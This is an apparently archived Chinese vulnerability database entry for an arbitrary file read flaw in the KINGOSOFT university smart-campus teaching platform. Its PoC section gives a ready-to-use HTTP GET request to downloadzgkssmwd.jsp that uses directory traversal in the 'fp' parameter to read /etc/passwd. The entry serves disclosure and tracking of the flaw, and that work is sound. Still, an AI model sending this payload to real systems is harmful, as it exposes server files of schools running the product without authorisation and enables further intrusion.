---
title: KINGOSOFT高校智慧校园教学综合服务平台 downloadzgkssmwd 任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件或目录访问
vendor: ''
product: 高校智慧校园教学综合服务平台
published: '2025-11-03'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1985169983558258688
biupoc_url: https://poc.biu.life/ti/cNW2jvrj3Kb81W3kJ9vwXRstqXx6t979gHzoE--p2TTqLoRzOI001yffKZIEKnDDTHi476CeCXTwtXepMNGsyeOy75fqwG_8hXAIMu86RBHebNgcXeTavVikaVFUTvvGsWAdbvUGdyfiNowJgV406FZFtj608DdD
references:
- https://cn-sec.com/archives/4667264.html
- https://cn-sec.com/archives/tag/kingosoft
- https://cn-sec.com/archives/tag/zgkssmwd
- https://cn-sec.com/archives/tag/%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96/page/9
- https://m.freebuf.com/news/455386.html
---

# KINGOSOFT高校智慧校园教学综合服务平台 downloadzgkssmwd 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cNW2jvrj3Kb81W3kJ9vwXRstqXx6t979gHzoE--p2TTqLoRzOI001yffKZIEKnDDTHi476CeCXTwtXepMNGsyeOy75fqwG_8hXAIMu86RBHebNgcXeTavVikaVFUTvvGsWAdbvUGdyfiNowJgV406FZFtj608DdD) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件或目录访问
- **影响产品**：高校智慧校园教学综合服务平台
- **收录日期**：2025-11-03
- **PoC 状态**：Public

## 描述

KINGOSOFT高校智慧校园教学综合服务平台 downloadzgkssmwd 任意文件读取漏洞

## PoC

```http
GET /zgks/downloadzgkssmwd.jsp?fp=../../../../../../../../../../../etc/passwd HTTP/1.1
```

独立文件：[`pocs/2025/2025_kingosoft高校智慧校园教学综合服务平台-downloadzgkssmwd-任意文件读取漏洞.http`](../../pocs/2025/2025_kingosoft高校智慧校园教学综合服务平台-downloadzgkssmwd-任意文件读取漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1985169983558258688
- https://cn-sec.com/archives/4667264.html
- https://cn-sec.com/archives/tag/kingosoft
- https://cn-sec.com/archives/tag/zgkssmwd
- https://cn-sec.com/archives/tag/%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96/page/9
- https://m.freebuf.com/news/455386.html
